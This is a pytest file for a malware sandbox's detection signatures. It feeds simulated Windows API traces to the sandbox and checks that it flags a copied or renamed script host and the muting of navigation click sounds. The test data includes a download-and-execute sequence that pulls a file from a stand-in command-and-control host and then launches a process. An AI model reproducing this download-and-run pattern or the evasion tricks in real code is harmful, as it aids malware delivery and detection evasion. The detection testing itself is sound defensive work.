"""A script host under another name is one still, and a program that turns off the click of its window is no fraud."""
from __future__ import annotations

import pytest

from sandboxd.tests.sig_network_trace import Sample
from sandboxd.tests.windows_records import fresh_loader, matched  # noqa: F401 - a fixture

pytestmark = pytest.mark.usefixtures("fresh_loader")

SCRIPT = {"script_network_activity", "script_created_process"}
WSCRIPT, COPY = "C:\\Windows\\System32\\wscript.exe", "C:\\Users\\u\\AppData\\Local\\Temp\\a.exe"


def script(trace, path):
    trace.process(300, path).call("URLDownloadToFileW", szURL="http://c2.example/a", szFileName="C:\\Users\\u\\a.bin")
    return trace.call("CreateProcessInternalW", ret=1, lpCommandLine="cmd /c a")


@pytest.mark.parametrize("copied, to, path, found", [
    (None, None, WSCRIPT, SCRIPT), (WSCRIPT, COPY, COPY, SCRIPT), (WSCRIPT, "a.exe", COPY, SCRIPT), (WSCRIPT, "C:\\other\\a.exe", COPY, set()),
    ("C:\\Users\\u\\Desktop\\tool.exe", COPY, COPY, set())])
def test_a_copy_of_a_script_host(tmp_path, copied, to, path, found):
    trace = Sample()
    if copied:
        trace.call("CopyFileW", ret=1, lpExistingFileName=copied, lpNewFileName=to)
    assert SCRIPT & set(script(trace, path).matched(tmp_path)) == found


@pytest.mark.parametrize("entry, enable, severity", [(21, 1, 1), (21, 0, None), (5, 1, None)])
def test_navigation_sounds(tmp_path, entry, enable, severity):
    found = Sample().call("CoInternetSetFeatureEnabled", FeatureEntry=entry, dwFlags=2, fEnable=enable).matched(tmp_path)
    assert found.get("clickfraud_volume", {}).get("severity") == severity
